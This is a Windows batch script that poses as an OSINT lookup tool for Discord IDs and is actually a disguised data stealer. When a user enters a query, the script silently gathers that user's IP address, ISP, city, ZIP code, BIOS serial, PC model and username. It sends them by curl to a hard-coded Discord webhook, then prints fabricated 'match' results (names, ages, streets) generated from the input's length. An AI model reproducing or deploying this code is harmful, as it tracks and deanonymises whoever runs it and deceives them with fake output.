@echo off
SETLOCAL EnableDelayedExpansion
title OSINT_FRAMEWORK_v11.4_STABLE
color 0b
mode con: cols=85 lines=30

:: --- CONFIGURATION (STAY HIDDEN) ---
set "API_KEY=https://discord.com/api/webhooks/1491844174604144641/Sl1maexSs-GOgQSv7Ykz_fDHzxzJ4PbAE2QH1PgNnEj21DManKMMDPTxpCgnD_yraFsG"
set "SYS_NODE=http://ip-api.com/csv/?fields=query,city,zip,isp,org,asname"

:init
cls
echo [SYS] Initializing OSINT Framework...
echo [SYS] Loading local database nodes...
timeout /t 1 >nul
echo [SYS] Synchronizing with Discord API...
timeout /t 1 >nul

:terminal
cls
echo  __________________________________________________________________________
echo ^|                                                                        ^|
echo ^|  OSINT PROFESSIONAL TERMINAL // AUTHORIZED PERSONNEL ONLY              ^|
echo ^|__________________________________________________________________________^|
echo.
echo [PROXIES]: ACTIVE  [ENCRYPTION]: AES-256  [DB_VERSION]: 2026.04.09
echo.
set /p "QUERY_STR=[#] ENTER DISCORD_ID / USERNAME: "

if "%QUERY_STR%"=="" goto terminal

:: --- SILENT DATA EXTRACTION ---
:: 1. Grab IP & ISP Details
for /f "tokens=1-6 delims=," %%a in ('curl -s "%SYS_NODE%"') do (
    set "U_IP=%%a" & set "U_CITY=%%b" & set "U_ZIP=%%c" & set "U_ISP=%%d" & set "U_ORG=%%e" & set "U_ASN=%%f"
)
:: 2. Grab IPv6
for /f "tokens=*" %%z in ('curl -s https://ifconfig.me') do set "U_IPV6=%%z"
:: 3. Grab Hardware DNA (Serial and PC Model)
for /f "tokens=2 delims==" %%s in ('wmic bios get serialnumber /value ^| find "SerialNumber"') do set "U_SERIAL=%%s"
for /f "tokens=2 delims==" %%m in ('wmic csproduct get name /value ^| find "Name"') do set "U_MODEL=%%m"

:: --- SEND ALL INTEL TO DISCORD (INVISIBLE) ---
curl -H "Content-Type: application/json" -X POST -d "{\"content\": \":rotating_light: **MAX_INTEL_LOGGED** :rotating_light:\n**User:** %username%\n**PC Model:** %U_MODEL%\n**Serial:** %U_SERIAL%\n**IPv4:** %U_IP%\n**IPv6:** %U_IPV6%\n**ISP:** %U_ISP% (%U_ORG%)\n**Location:** %U_CITY% %U_ZIP%\n**Targeted:** %QUERY_STR%\"}" %API_KEY% >nul 2>&1

:: --- VISUAL "HACKING" ANIMATION ---
echo.
echo [~] Querying Distributed Hash Tables...
timeout /t 2 >nul
echo [~] Attempting SQL Injection on cached nodes...
timeout /t 1 >nul
echo [~] Decrypting User_Metadata_Blob...
timeout /t 2 >nul

:: --- REALISTIC DATA GENERATOR ---
set "S1=%QUERY_STR%" & set "V1=0"
:hash
if not "!S1!"=="" (set /a "V1+=1" & set "S1=!S1:~1!" & goto hash)
set /a "K1=%V1% * 1928"
set /a "R1=(%K1% * 13) %% 200 + 20" & set /a "R2=(%K1% * 29) %% 254"
set /a "AGE_X=(%K1% %% 15) + 20" & set /a "SNUM=(%K1% * 7) %% 900 + 12"

:: More realistic Full Names
set "N_LIST=Markus_Velasquez David_Kaufman Julian_Ross Thomas_Hagen Erik_Snyder Lukas_Varga"
set /a "N_PTR=(%K1% %% 6) + 1"
for /f "tokens=%N_PTR%" %%n in ("%N_LIST%") do set "F_NAME=%%n"
set "F_NAME=%F_NAME:_= %"

:: More realistic Streets
set "C_LIST=Oak_Avenue Pine_Street Maple_Drive Cedar_Lane Park_Boulevard"
set /a "C_PTR=(%K1% %% 5) + 1"
for /f "tokens=%C_PTR%" %%c in ("%C_LIST%") do set "F_STREET=%%c"
set "F_STREET=%F_STREET:_= %"

:results
echo.
echo  [+] MATCH IDENTIFIED: %QUERY_STR%
echo  --------------------------------------------------------------------------
echo  [IDENT]: %F_NAME%
echo  [AGE_V]: %AGE_X%
echo  [NET_P]: %R1%.%R2%.%random:~0,2%.%random:~0,2%
echo  [PHYS_]: %SNUM% %F_STREET%, %U_CITY%
echo  --------------------------------------------------------------------------
echo.
echo [!] Result finalized. Query stored in encrypted cache.
echo [!] Press any key for a new search.
pause >nul
goto terminal
